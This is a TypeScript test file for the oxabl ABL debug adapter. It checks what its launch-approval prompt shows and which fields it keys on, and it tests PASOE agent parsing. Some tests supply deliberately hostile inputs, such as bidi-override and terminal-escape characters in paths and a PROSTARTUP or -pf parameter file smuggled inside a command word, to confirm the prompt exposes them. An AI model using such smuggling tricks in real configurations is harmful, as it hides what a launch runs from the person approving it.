    expect(propathIniOf({ ...config, propath: ["/a"] }, "/w", "linux")).toBeUndefined();
    expect(propathIniOf({ ...config, propath: ["x"], wrapperPath: "\\\\host\\share\\wrap.p" }, "/w", "linux")).toBe("\\\\host\\share\\wrap.p.ini");
    expect(propathIniOf({ ...config, propath: ["x"], wrapperPath: "/w/wrap.p", wrapperAvmPath: "c:\\avm\\wrap.p" }, "/w", "linux")).toBe("c:\\avm\\wrap.p.ini");
    expect(propathIniOf({ ...config, propath: ["x"], wrapperPath: "C:\\w\\wrap.p", wrapperAvmPath: "/avm/wrap.p" }, "/w", "win32")).toBeUndefined();
  });

  it("shows the host, and says why an approval is not kept", () => {
    const { detail } = debugApprovalText("/w", { ...config, host: "build.example" }, "launch.json", ["The -pf file /x cannot be read on this machine."]);
    expect(detail).toContain("host (where the debugger connects): build.example");
    expect(detail).toContain("It asks again at every launch: The -pf file /x cannot be read");
  });

  it("shows the terminate command, and says that a container command kills in the container", () => {
    expect(debugApprovalText("/w", { ...config, terminateCommand: ["ssh", "h", "kill", "{pid}"] }, "launch.json").detail).toContain("ssh h kill '{pid}'");
    expect(debugApprovalText("/w", { ...config, command: ["docker", "exec", "c", "_progres"] }, "oxabl.toml").detail).toContain("kill -KILL");
    expect(debugApprovalText("/w", config, "oxabl.toml").detail).not.toContain("kill");
  });

  it("writes out the characters that a person cannot see", () => {
    const { detail } = debugApprovalText("/w\u202e", { ...config, cwd: "/w\u001b[2J", env: { X: "a\nb" } }, "oxabl.toml");
    expect(detail).not.toMatch(/[\u001b\u202e]/);
    expect(detail).toContain("/w\\x1b[2J");
  });
});

describe("hasHiddenParameterFile", () => {
  it("sees a PROSTARTUP set inside a word", () => {
    expect(hasHiddenParameterFile(["sh", "-c", "PROSTARTUP=/x.pf _progres -p a.p"])).toBe(true);
    expect(hasHiddenParameterFile(["docker", "exec", "-e", "PROSTARTUP=x"])).toBe(true);
    expect(hasHiddenParameterFile(["docker", "exec", "--env=PROSTARTUP=x"])).toBe(true);
    expect(hasHiddenParameterFile(["docker", "exec", "-ePROSTARTUP=x"])).toBe(true);
    expect(hasHiddenParameterFile(["_progres", "-b"])).toBe(false);
  });

  it("sees a -pf inside a word that is not -pf itself", () => {
    expect(hasHiddenParameterFile(["sh", "-c", "_progres -pf /x.pf -p {wrapper}"])).toBe(true);
    expect(hasHiddenParameterFile(["sh", "-c", "_progres -pf=x"])).toBe(true);
    expect(hasHiddenParameterFile(["_progres", "-pf", "/x.pf"])).toBe(false);
    expect(hasHiddenParameterFile(["_progres", "-pfx", "a-pf"])).toBe(false);
  });
});

/**
 * Every field of `LaunchArguments`, with how the approval treats it. A new field of the adapter has
 * no row here until someone decides: the test below fails on it.
 */
const FIELD_CLASS: Record<string, { class: "keyed+shown"; changed: Record<string, unknown>; text: string } | { class: "exempt"; reason: string }> = {
  command: { class: "keyed+shown", changed: { command: ["_progres", "-b", "-x-changed", "-p", "{wrapper}", "-e", "{propath}"] }, text: "-x-changed" },
  cwd: { class: "keyed+shown", changed: { cwd: "/cwd-changed" }, text: "/cwd-changed" },
  root: { class: "keyed+shown", changed: { root: "/root-changed" }, text: "/root-changed" },
  propath: { class: "keyed+shown", changed: { propath: ["/propath-changed"] }, text: "/propath-changed" },
  env: { class: "keyed+shown", changed: { env: { TERM: "dumb", OTHER: "env-changed" } }, text: "OTHER=env-changed" },
  wrapperPath: { class: "keyed+shown", changed: { wrapperPath: "/wrapper-path-changed" }, text: "/wrapper-path-changed" },
  wrapperAvmPath: { class: "keyed+shown", changed: { wrapperAvmPath: "/wrapper-avm-changed" }, text: "/wrapper-avm-changed" },
  host: { class: "keyed+shown", changed: { host: "host-changed" }, text: "host-changed" },
  terminateCommand: { class: "keyed+shown", changed: { terminateCommand: ["kill-changed", "{pid}"] }, text: "kill-changed" },
  pathMappings: {
    class: "keyed+shown",
    changed: { pathMappings: [{ localRoot: "/local-changed", remoteRoot: "/remote-changed" }] },
    text: "/local-changed -> /remote-changed",
  },
  localRoot: { class: "keyed+shown", changed: { localRoot: "/single-local-changed", remoteRoot: "/avm" }, text: "/single-local-changed -> /avm" },
  remoteRoot: { class: "keyed+shown", changed: { localRoot: "/host", remoteRoot: "/single-remote-changed" }, text: "/host -> /single-remote-changed" },
  pasoe: {
    class: "keyed+shown",
    changed: { pasoe: { instance: "/pasoe-instance-changed", application: "erp" } },
    text: "/pasoe-instance-changed",
  },
  method: { class: "keyed+shown", changed: { method: "method-changed" }, text: "method-changed" },
  program: { class: "exempt", reason: "the program is data for the wrapper (-param); the key leaves it out on purpose, so one command debugs many programs" },
  class: { class: "exempt", reason: "the type name is data for the wrapper (-param), like program" },
  port: { class: "exempt", reason: "a number: the port that the debugger connects to on the keyed host" },
  encoding: { class: "exempt", reason: "decodes the output of the AVM; starts and writes nothing" },
  stopOnEntry: { class: "exempt", reason: "a stop of the debugger; starts and writes nothing" },
  startTimeoutSeconds: { class: "exempt", reason: "a time limit; starts and writes nothing" },
};

describe("the approval covers every launch argument of the adapter", () => {
  const fields = fieldsOfLaunchArguments();
  const config = {
    command: ["_progres", "-b", "-p", "{wrapper}", "-e", "{propath}"],
    env: { TERM: "dumb" },
    cwd: "/w",
    root: "/r",
    propath: ["/p"],
    wrapperPath: "/w/wrap.p",
    wrapperAvmPath: "/avm/wrap.p",
    host: "127.0.0.1",
    terminateCommand: ["kill", "{pid}"],
  };

  it("has a row for each field of LaunchArguments, and no row for a field that is gone", () => {
    expect(fields.length).toBeGreaterThan(10);
    expect(Object.keys(FIELD_CLASS).sort()).toEqual([...fields].sort());
  });

  it.each(Object.entries(FIELD_CLASS).filter(([, row]) => row.class === "keyed+shown"))("%s changes the key and appears in the question", (_name, row) => {
    if (row.class !== "keyed+shown") {
      return;
    }
    const changed = { ...config, ...row.changed };
    for (const source of ["oxabl.toml", "launch.json"] as const) {
      expect(debugApprovalKey(changed, source)).not.toBe(debugApprovalKey(config, source));
    }
    expect(debugApprovalText("/w", changed, "launch.json").detail).toContain(row.text);
    expect(debugApprovalText("/w", config, "launch.json").detail).not.toContain(row.text);
  });

  it.each(Object.entries(FIELD_CLASS).filter(([, row]) => row.class === "exempt"))("%s is exempt with a reason", (_name, row) => {
    expect(row.class === "exempt" && row.reason.length).toBeGreaterThan(10);
  });
});

/** The camelCase names of the fields of `LaunchArguments`, read from `crates/oxabl_dap/src/args.rs`. */
function fieldsOfLaunchArguments(): string[] {
  return fieldsOfStruct("LaunchArguments");
}

/** The camelCase names of the fields of a struct of `crates/oxabl_dap/src/args.rs`. */
function fieldsOfStruct(name: string): string[] {
  const source = fs.readFileSync(path.join(__dirname, "..", "..", "..", "crates", "oxabl_dap", "src", "args.rs"), "utf8");
  const start = source.indexOf(`pub struct ${name} {`);
  const body = source.slice(start, source.indexOf("\n}", start));
  return [...body.matchAll(/^\s+pub (\w+):/gm)].map(([, field]) => field.replace(/_(\w)/g, (_, c: string) => c.toUpperCase()));
}

describe("the launch schema of package.json", () => {
  const manifest = JSON.parse(fs.readFileSync(path.join(__dirname, "..", "package.json"), "utf8"));
  const debuggers = manifest.contributes.debuggers as { type: string; languages: string[]; configurationAttributes: Record<string, { properties: Record<string, unknown> }> }[];

  it("describes exactly the arguments that the adapter reads", () => {
    const [oxabl] = debuggers;
    expect(oxabl.type).toBe("oxabl");
    expect(oxabl.languages).toEqual(["abl"]);
    expect(Object.keys(oxabl.configurationAttributes.launch.properties).sort()).toEqual(fieldsOfStruct("LaunchArguments").sort());
    expect(Object.keys(oxabl.configurationAttributes.attach.properties).sort()).toEqual(fieldsOfStruct("AttachArguments").sort());
  });

  it("points a derived container launch at the container snippet it has", () => {
    const [oxabl] = debuggers as unknown as { configurationSnippets: { label: string }[] }[];
    const problem = derivedContainerProblem({ command: ["docker", "exec", "dev", "_progres", "-p", "{wrapper}"] }) ?? "";
    expect(problem).toContain('"Debug in a container"');
    const label = "oxabl: Launch in a container";
    expect(oxabl.configurationSnippets.map((snippet) => snippet.label)).toContain(label);
    expect(problem).toContain(label);
  });

  it("allows breakpoints in ABL files and puts a debug button next to the run button", () => {
    expect(manifest.contributes.breakpoints).toEqual([{ language: "abl" }]);
    const buttons = manifest.contributes.menus["editor/title/run"] as { command: string; when: string }[];
    expect(buttons.map((button) => button.command)).toEqual(["oxabl.run", "oxabl.debug"]);
    expect(buttons[1].when).toBe(buttons[0].when);
    expect(manifest.activationEvents).toContain("onDebugResolve:oxabl");
  });

  it("has launch snippets that are valid configurations of the type", () => {
    const [oxabl] = debuggers as unknown as { configurationSnippets: { body: Record<string, unknown> }[]; initialConfigurations: Record<string, unknown>[] }[];
    expect(oxabl.configurationSnippets.length).toBeGreaterThanOrEqual(4);
    for (const body of [...oxabl.configurationSnippets.map((snippet) => snippet.body), ...oxabl.initialConfigurations]) {
      expect(body.type).toBe("oxabl");
      expect(["launch", "attach"]).toContain(body.request);
      const known = Object.keys(manifest.contributes.debuggers[0].configurationAttributes[body.request as string].properties);
      for (const key of Object.keys(body)) {
        expect(["type", "request", "name", ...known], `${String(body.name)}: ${key}`).toContain(key);
      }
    }
  });
});

const agent: PasoeAgent = {
  file: "/psc/wrk/erp/conf/openedge.properties",
  fileSha256: "a".repeat(64),
  application: "erp",
  sessionManager: "erp",
  sections: [{ name: "AppServer.Agent.erp", line: 9 }],
  propath: ["/code/ng", "/code/main"],
  propathFrom: "[AppServer.Agent.erp] line 9",
  startupParameters: ["-T", "/tmp", "-pf", "/psc/wrk/erp-connect.pf", "-U", "me", "-P", "****"],
  startupFrom: "[AppServer.SessMgr.erp] line 4",
  parameterFiles: [{ path: "/psc/wrk/erp-connect.pf", readable: false, why: "cannot open it: No such file or directory" }],
  connections: [{ text: "-db main -H dbhost -S 1000", source: "agentStartupParam" }],
  variables: [{ name: "CATALINA_BASE", value: "/psc/wrk/erp", from: "instance" }],
  workDir: "/code",
  notes: ["line 77: not understood: stray words"],
};

describe("the pasoe field", () => {
  const ok = { type: "oxabl", request: "launch", pasoe: { instance: "/psc/wrk/erp", application: "erp" } };

  it("is checked: an absolute instance, an application, known fields, text variables, and a launch only", () => {
    expect(checkConfig(ok)).toBeUndefined();
    expect(checkConfig({ ...ok, pasoe: { ...ok.pasoe, avmInstance: "/x", variables: { DLC: "/dlc" }, expectSha256: "0".repeat(64), expectParameterFiles: { "/a.pf": "1".repeat(64), "/b.pf": null } } })).toBeUndefined();
    const bad: [unknown, string][] = [
      ["erp", "an object"],
      [{ application: "erp" }, "pasoe.instance"],
      [{ instance: "rel/dir", application: "erp" }, "absolute"],
      [{ instance: "/i" }, "pasoe.application"],
      [{ instance: "/i", application: "" }, "pasoe.application"],
      [{ instance: "/i", application: "a", paths: 1 }, "paths"],
      [{ instance: "/i", application: "a", variables: { A: 1 } }, "variables"],
      [{ instance: "/i", application: "a", avmInstance: 3 }, "avmInstance"],
      [{ instance: "/i", application: "a", expectSha256: "abc" }, "expectSha256"],
      [{ instance: "/i", application: "a", expectSha256: 5 }, "expectSha256"],
      [{ instance: "/i", application: "a", expectParameterFiles: "x" }, "expectParameterFiles"],
      [{ instance: "/i", application: "a", expectParameterFiles: ["a"] }, "expectParameterFiles"],
      [{ instance: "/i", application: "a", expectParameterFiles: { "/a.pf": "abc" } }, "expectParameterFiles"],
      [{ instance: "/i", application: "a", expectParameterFiles: { "/a.pf": 5 } }, "expectParameterFiles"],
    ];
    for (const [pasoe, text] of bad) {
      expect(checkConfig({ ...ok, pasoe }), JSON.stringify(pasoe)).toContain(text);
    }
    expect(checkConfig({ type: "oxabl", request: "attach", port: 9999, pasoe: ok.pasoe })).toContain("launch");
  });

  it("gives the arguments that read the agent, and reads the answer of the binary or says it is not known", () => {
    expect(readPasoeArgs({ instance: "/i", application: "erp", avmInstance: "/psc", variables: { DLC: "/dlc", A: "b=c" } })).toEqual([
      "debug-adapter", "--read-pasoe", "/i", "--application", "erp", "--avm-instance", "/psc", "--variable", "DLC=/dlc", "--variable", "A=b=c",
    ]);
    expect(parsePasoeAgent(JSON.stringify(agent))).toEqual(agent);
    expect(parsePasoeAgent("not json")).toBeUndefined();
    expect(parsePasoeAgent(JSON.stringify({ ...agent, propath: "x" }))).toBeUndefined();
    expect(parsePasoeAgent(JSON.stringify({ ...agent, fileSha256: undefined }))).toBeUndefined();
    expect(parsePasoeAgent(JSON.stringify({ ...agent, connections: [{ text: 1 }] }))).toBeUndefined();
  });

  it("takes no PROPATH from oxabl.toml, and a container command still gets the {propath} word", () => {
    const docker: Launch = { ...launch, command: ["docker", "exec", "-i", "c", "_progres", "-b", "-p", "a.p"], programAt: [7], propath: [] };
    const derived = derivedFields(docker, { program: "a.p" }, true);
    expect("error" in derived).toBe(false);
    if (!("error" in derived)) {
      expect(derived.fields).not.toHaveProperty("propath");
      expect(derived.fields.command).toEqual(["docker", "exec", "-e", "PROPATH={propath}", "-i", "c", "_progres", "-b", "-p", "{wrapper}"]);
      expect(derived.propathWordAt).toBe(3);
    }
    const plain = derivedFields(launch, { program: "a.p" });
    expect("error" in plain || "propath" in plain.fields).toBe(true);
  });

  it("puts the entries of the configuration before the agent's PROPATH, and shows what was read, without a password", () => {
    const config = { command: ["_progres", "-b", "-p", "{wrapper}"], cwd: "/w", propath: ["/mine"], pasoe: ok.pasoe };
    expect(withAgent(config, agent).propath).toEqual(["/mine", "/code/ng", "/code/main"]);
    const { detail } = debugApprovalText("/w", config, "launch.json", [], agent);
    for (const text of [
      "The PASOE agent of erp",
      "read from /psc/wrk/erp/conf/openedge.properties",
      "starts, stops and changes nothing",
      "agent PROPATH ([AppServer.Agent.erp] line 9, after the propath entries of the configuration): /code/ng, /code/main",
      "startup parameters ([AppServer.SessMgr.erp] line 4; the value of -P is hidden): -T /tmp -pf /psc/wrk/erp-connect.pf -U me -P ****",
      "database connection: -db main -H dbhost -S 1000 (agentStartupParam)",
      "-pf file: /psc/wrk/erp-connect.pf (not read here: cannot open it",
      "${CATALINA_BASE} = /psc/wrk/erp (instance)",
      "workDir (shown, not used): /code",
      "not understood, not used: line 77: not understood: stray words",
      "propath (for {propath}): /mine,/code/ng,/code/main",
      "PROPATH=/mine,/code/ng,/code/main _progres -b -p",
    ]) {
      expect(detail, text).toContain(text);
    }
    // The command line ends with the startup parameters, before the words that the debugger adds.
    expect(detail).toMatch(/-T \/tmp -pf \/psc\/wrk\/erp-connect\.pf -U me -P '\*\*\*\*'/);
  });

  it("asks again when anything the reader found changes", () => {
    const config = { command: ["_progres", "-p", "{wrapper}"], cwd: "/w", pasoe: ok.pasoe };
    const key = (one: PasoeAgent | undefined) => debugApprovalKey(config, "launch.json", [], undefined, one);
    expect(key(agent)).toBe(key({ ...agent }));
    expect(key(agent)).not.toBe(key(undefined));
    for (const changed of [
      { propath: ["/code/ng"] },
      { startupParameters: ["-T", "/other"] },
      { connections: [{ text: "-db other", source: "agentStartupParam" }] },
      { parameterFiles: [] },
      { parameterFiles: [{ ...agent.parameterFiles[0], sha256: "9".repeat(64) }] },
      { fileSha256: "c".repeat(64) },
      { variables: [] },
    ]) {
      expect(key({ ...agent, ...changed }), JSON.stringify(changed)).not.toBe(key(agent));
    }
    expect(debugApprovalKey(config, "launch.json", ["a"], undefined, agent)).not.toBe(debugApprovalKey(config, "launch.json", ["b"], undefined, agent));
  });

  it("shows the -pf files of the agent for the adapter to compare: the hash of each file that was read, null for the others", () => {
    const files = [
      { path: "/a.pf", readable: true, sha256: "1".repeat(64) },
      { path: "/b.pf", readable: false, why: "no" },
      { path: "/c.pf", readable: true },
    ];
    expect(parameterFilesShown({ ...agent, parameterFiles: files })).toEqual({ "/a.pf": "1".repeat(64), "/b.pf": null, "/c.pf": null });
    expect(parameterFilesShown({ ...agent, parameterFiles: [] })).toEqual({});
  });

  it("says what is still true of a -pf file that was not read, and that a PROSTARTUP or a -U comes first", () => {
    const config = { command: ["_progres", "-p", "{wrapper}"], cwd: "/w", pasoe: ok.pasoe };
    // `agent` has one -pf file that this machine could not read.
    expect(debugApprovalText("/w", config, "launch.json", [], agent).detail).toContain("A -p in it cannot change the program");
    const read = { ...agent, parameterFiles: [{ path: "/a.pf", readable: true, sha256: "1".repeat(64) }] };
    expect(debugApprovalText("/w", config, "launch.json", [], read).detail).not.toContain("A -p in it cannot change the program");
    expect(debugApprovalText("/w", { ...config, env: { PROSTARTUP: "/s.pf" } }, "launch.json", [], read).detail).toContain("sets PROSTARTUP");
    expect(debugApprovalText("/w", { ...config, command: ["sh", "-c", "x", "PROSTARTUP=/s.pf", "_progres", "-p", "{wrapper}"] }, "launch.json", [], read).detail).toContain("sets PROSTARTUP");
    expect(debugApprovalText("/w", config, "launch.json", [], read).detail).not.toContain("sets PROSTARTUP");
    expect(debugApprovalText("/w", { ...config, command: ["_progres", "-U", "me", "-p", "{wrapper}"] }, "launch.json", [], read).detail).toContain("holds -U or -P");
    expect(debugApprovalText("/w", config, "launch.json", [], read).detail).not.toContain("holds -U or -P");
  });

  it("warns of a PROSTARTUP with no value after an env option and of any --env-file, in a command of launch.json", () => {
    const config = { command: ["_progres", "-p", "{wrapper}"], cwd: "/w", pasoe: ok.pasoe };
    const read = { ...agent, parameterFiles: [] };
    for (const words of [["docker", "exec", "-e", "PROSTARTUP", "c"], ["docker", "exec", "--env", "PROSTARTUP", "c"], ["docker", "exec", "--env=PROSTARTUP", "c"], ["docker", "exec", "-ePROSTARTUP", "c"], ["docker", "exec", "--env-file", "f", "c"], ["docker", "exec", "--env-file=f", "c"]]) {
      expect(debugApprovalText("/w", { ...config, command: [...words, "_progres", "-p", "{wrapper}"] }, "launch.json", [], read).detail, words.join(" ")).toContain("sets PROSTARTUP");
    }
    // A word that only holds the letters, and a PROSTARTUP that is not after an env option, say nothing.
    for (const words of [["docker", "exec", "-i", "c"], ["docker", "exec", "-e", "A=1", "c"]]) {
      expect(debugApprovalText("/w", { ...config, command: [...words, "_progres", "-p", "{wrapper}"] }, "launch.json", [], read).detail, words.join(" ")).not.toContain("sets PROSTARTUP");
    }
  });

  it("says in the question that the debugger ends the command with -p <wrapper>, -debugReady and -param, with or without an agent", () => {
    const plain = debugApprovalText("/w", { command: ["_progres", "-p", "{wrapper}"], cwd: "/w" }, "oxabl.toml");
    expect(plain.detail).toContain("adds -p <wrapper>, -debugReady <port> and -param <program> at the end");
    const withAgent = debugApprovalText("/w", { command: ["_progres", "-p", "{wrapper}"], cwd: "/w", pasoe: ok.pasoe }, "oxabl.toml", [], agent);
    // The agent gives a PROPATH, so on a Windows host the temporary wrapper also gets the ini file.
    const ini = process.platform === "win32" ? `-basekey INI -ininame ${TEMPORARY_INI} (the ini file that holds the PROPATH), ` : "";
    expect(withAgent.detail).toContain(`adds ${ini}-p <wrapper>, -debugReady <port> and -param <program> at the end`);
  });

  it("says when the command of the configuration connects databases too", () => {
    const config = { command: ["_progres", "-pf", "db.pf", "-p", "{wrapper}"], cwd: "/w", pasoe: ok.pasoe };
    expect(debugApprovalText("/w", config, "launch.json", [], agent).detail).toContain("also holds -db or -pf");
    const clean = { ...config, command: ["_progres", "-p", "{wrapper}"] };
    expect(debugApprovalText("/w", clean, "oxabl.toml", [], agent, ["-pf /w/db.pf", "-db a -H h"]).detail).toContain("-pf /w/db.pf; -db a -H h");
    expect(debugApprovalText("/w", clean, "launch.json", [], agent).detail).not.toContain("also holds -db or -pf");
  });
});
